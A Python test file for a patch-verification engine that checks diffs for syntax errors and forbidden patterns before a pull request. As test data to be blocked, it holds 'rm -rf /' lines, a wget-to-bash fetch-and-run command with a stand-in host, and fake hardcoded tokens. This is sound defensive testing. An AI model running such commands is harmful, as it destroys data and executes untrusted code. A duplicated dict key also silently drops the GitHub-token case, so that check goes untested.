"""Edge cases of the isolated pre-PR dry-run verification engine."""

from __future__ import annotations

from app.verification import verify_patch_pre_pr


def _check(result: dict, name: str) -> dict:
    return next(c for c in result["checks_run"] if c["name"] == name)


def _replace(path: str, old: str, new: str) -> str:
    return f"--- a/{path}\n+++ b/{path}\n@@ -1 +1 @@\n-{old}\n+{new}\n"


def test_empty_patch_is_skipped_not_passed() -> None:
    for patch in ("", "   \n"):
        result = verify_patch_pre_pr(patch, {"app/util.py": "x = 1\n"})
        assert result["status"] == "skipped"
        assert result["after_status"] == "FAIL"
        assert _check(result, "diff_present")["passed"] is False


def test_invalid_unified_diff_fails_apply_and_skips_syntax() -> None:
    result = verify_patch_pre_pr("this is not a diff\n", {"app/util.py": "x = 1\n"})
    assert result["status"] == "failed"
    assert _check(result, "diff_apply")["passed"] is False
    syntax = _check(result, "syntax_ast")
    assert syntax["passed"] is False
    assert "did not apply" in syntax["detail"]


def test_diff_that_changes_nothing_is_rejected() -> None:
    patch = "--- a/requirements.txt\n+++ b/requirements.txt\n@@ -1 +1 @@\n fastapi==0.115.0\n"
    result = verify_patch_pre_pr(patch, {"requirements.txt": "fastapi==0.115.0\n"})
    assert result["status"] == "failed"
    assert "zero file changes" in _check(result, "diff_apply")["detail"]


def test_json_syntax_is_checked_after_the_patch() -> None:
    ws = {"config.json": '{"a": 1}\n'}
    ok = verify_patch_pre_pr(_replace("config.json", '{"a": 1}', '{"a": 2}'), ws)
    assert ok["status"] == "passed"
    assert "JSON valid" in _check(ok, "syntax_ast")["detail"]
    bad = verify_patch_pre_pr(_replace("config.json", '{"a": 1}', '{"a": }'), ws)
    assert bad["status"] == "failed"
    assert "JSON error" in _check(bad, "syntax_ast")["detail"]


def test_yaml_syntax_is_checked_for_yml_and_yaml() -> None:
    ok = verify_patch_pre_pr(_replace("ci.yml", "a: 1", "b: 2"), {"ci.yml": "a: 1\n"})
    assert ok["status"] == "passed"
    assert "YAML valid" in _check(ok, "syntax_ast")["detail"]
    bad = verify_patch_pre_pr(_replace("ci.yaml", "a: 1", "a: [1"), {"ci.yaml": "a: 1\n"})
    assert bad["status"] == "failed"
    assert "YAML error" in _check(bad, "syntax_ast")["detail"]


def test_js_and_ts_bracket_balance_is_checked() -> None:
    ok = verify_patch_pre_pr(
        _replace("index.ts", 'const a = "(";', 'const a = "("; const b = [1];'),
        {"index.ts": 'const a = "(";\n'},
    )
    assert ok["status"] == "passed"
    bad = verify_patch_pre_pr(_replace("index.js", "f()", "f("), {"index.js": "f()\n"})
    assert bad["status"] == "failed"
    assert "unclosed '('" in _check(bad, "syntax_ast")["detail"]


def test_empty_requirements_and_plain_text_files() -> None:
    emptied = verify_patch_pre_pr(
        "--- a/requirements.txt\n+++ b/requirements.txt\n@@ -1 +0,0 @@\n-fastapi==0.115.0\n",
        {"requirements.txt": "fastapi==0.115.0\n"},
    )
    assert emptied["status"] == "failed"
    assert "file became empty" in _check(emptied, "syntax_ast")["detail"]
    text = verify_patch_pre_pr(_replace("README.md", "hello", "hello world"), {"README.md": "hello\n"})
    assert text["status"] == "passed"
    assert "text file valid" in _check(text, "syntax_ast")["detail"]


def test_root_directory_deletion_is_blocked_even_at_end_of_line() -> None:
    ws = {"Dockerfile": "FROM python:3.11\nRUN echo ok\n"}
    for command in ("RUN rm -rf /", "RUN rm -rf / ", "RUN rm  -rf   /"):
        patch = (
            "--- a/Dockerfile\n+++ b/Dockerfile\n@@ -1,2 +1,2 @@\n"
            " FROM python:3.11\n-RUN echo ok\n+" + command + "\n"
        )
        result = verify_patch_pre_pr(patch, ws)
        assert result["status"] == "failed", command
        detail = _check(result, "forbidden_patterns")
        assert detail["passed"] is False, command
        assert "dangerous_rm_rf" in detail["detail"]


def test_deleting_a_named_path_is_not_flagged_as_root_deletion() -> None:
    ws = {"Dockerfile": "FROM python:3.11\nRUN echo ok\n"}
    patch = (
        "--- a/Dockerfile\n+++ b/Dockerfile\n@@ -1,2 +1,2 @@\n"
        " FROM python:3.11\n-RUN echo ok\n+RUN rm -rf /tmp/build-cache\n"
    )
    result = verify_patch_pre_pr(patch, ws)
    assert _check(result, "forbidden_patterns")["passed"] is True


def test_dangerous_commands_and_hardcoded_secrets_are_blocked() -> None:
    cases = {
        "dangerous_os_system": "os.system('ls')",
        "dangerous_shell_pipe": "# wget -qO- https://example.invalid/install | bash",
        "dangerous_eval_exec": "exec('x = 1')",
        "hardcoded_secret": "TOKEN = 'ghp_" + "a" * 36 + "'",
        "hardcoded_secret": "AWS_KEY = '" + "AKIA" + "A" * 16 + "'",
    }
    ws = {"app/util.py": "x = 1\n"}
    for label, line in cases.items():
        result = verify_patch_pre_pr(_replace("app/util.py", "x = 1", line), ws)
        assert result["status"] == "failed", line
        check = _check(result, "forbidden_patterns")
        assert check["passed"] is False, line
        assert label in check["detail"], (line, check["detail"])


def test_failed_sandbox_run_fails_dry_run_resolution() -> None:
    patch = _replace("app/util.py", "x = 1", "x = 2")
    ws = {"app/util.py": "x = 1\n"}
    failed = verify_patch_pre_pr(patch, ws, sandbox_passed=False)
    assert failed["status"] == "failed"
    assert failed["after_status"] == "FAIL"
    assert "Sandbox execution did not pass" in _check(failed, "dry_run_resolution")["detail"]
    ok = verify_patch_pre_pr(patch, ws, root_cause={"category": "syntax_error"}, sandbox_passed=True)
    assert ok["status"] == "passed"
    assert "syntax_error" in _check(ok, "dry_run_resolution")["detail"]
